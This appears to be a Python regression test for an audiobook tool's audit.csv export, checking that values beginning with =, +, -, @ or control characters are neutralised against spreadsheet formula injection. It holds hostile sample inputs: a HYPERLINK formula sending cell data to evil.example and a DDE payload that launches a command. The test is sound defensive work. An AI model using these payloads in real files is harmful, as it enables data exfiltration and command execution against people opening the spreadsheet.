"""2026-12-24-support-11: audit.csv must not carry live spreadsheet formulas.

A folder name or catalogue title beginning with '=' (or + - @, or a control character) was written into
audit.csv verbatim. CSV quoting keeps the cell boundary but a spreadsheet still evaluates the formula when
the operator opens the report. The export now prefixes such text with a single quote.
"""

import csv
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

from audiobind import cli, config
from audiobind.catalog import Product
from audiobind.config import CONFIG
from audiobind.matching import Match

HOSTILE_PATH = '=HYPERLINK("http://evil.example/?"&A1,"click")'


def _unit(rel_path, title_guess):
    return SimpleNamespace(rel_path=rel_path, name=rel_path, parts=[1], n_files=1,
                           author_guess="+cmd|' /C calc'!A0", title_guess=title_guess)


def _audit(unit):
    product = Product(asin="B000000001", title="@SUM(1+1)", authors=["-2+3"], narrators=["Plain Reader"],
                      hours=10.5)
    return SimpleNamespace(hours=10.25, confidence="LOW",
                           match=Match(product=product, score=0.42, margin=-0.05),
                           chapters_available=False, action="review", notes=["\t=1+1", "fine note"])


class TestAuditCsvFormula(unittest.TestCase):
    def setUp(self):
        saved_effective = config._EFFECTIVE
        self.addCleanup(setattr, config, "_EFFECTIVE", saved_effective)
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        units = [_unit(HOSTILE_PATH, "  =1+1"), _unit("Author/Book", "Book")]
        patches = [
            mock.patch.object(CONFIG, "state_dir", Path(self.tmp.name)),
            mock.patch.object(cli, "State", lambda *_a, **_k: SimpleNamespace()),
            mock.patch.object(cli, "set_effective", lambda _state: None),
            mock.patch.object(cli, "discover_units", return_value=units),
            mock.patch.object(cli, "audit_unit", side_effect=_audit),
            mock.patch("builtins.print"),
        ]
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)

    def _rows(self):
        self.assertEqual(cli.cmd_audit(SimpleNamespace()), 0)
        with (Path(self.tmp.name) / "audit.csv").open(newline="", encoding="utf-8") as handle:
            return list(csv.DictReader(handle))

    def test_formula_leading_text_is_neutralised(self):
        hostile = self._rows()[0]
        self.assertEqual(hostile["rel_path"], "'" + HOSTILE_PATH)
        self.assertEqual(hostile["author_guess"], "'+cmd|' /C calc'!A0")
        self.assertEqual(hostile["title_guess"], "'  =1+1", "a formula behind leading spaces got through")
        self.assertEqual(hostile["match_title"], "'@SUM(1+1)")
        self.assertEqual(hostile["match_authors"], "'-2+3")
        self.assertEqual(hostile["notes"], "'\t=1+1; fine note")
        numeric = {"parts", "files", "hours", "score", "margin", "match_hours"}
        for column, cell in hostile.items():
            if column in numeric:
                continue
            self.assertFalse(cell[:1] in "=+-@\t\r\n" and cell,
                             f"{column} still opens as a formula: {cell!r}")

    def test_plain_text_and_numbers_unchanged(self):
        hostile, plain = self._rows()
        self.assertEqual(plain["rel_path"], "Author/Book")
        self.assertEqual(plain["title_guess"], "Book")
        self.assertEqual(plain["match_narrators"], "Plain Reader")
        self.assertEqual(hostile["margin"], "-0.05", "a numeric cell must stay a number")
        self.assertEqual(hostile["score"], "0.42")
        self.assertEqual(hostile["hours"], "10.25")


if __name__ == "__main__":
    unittest.main()
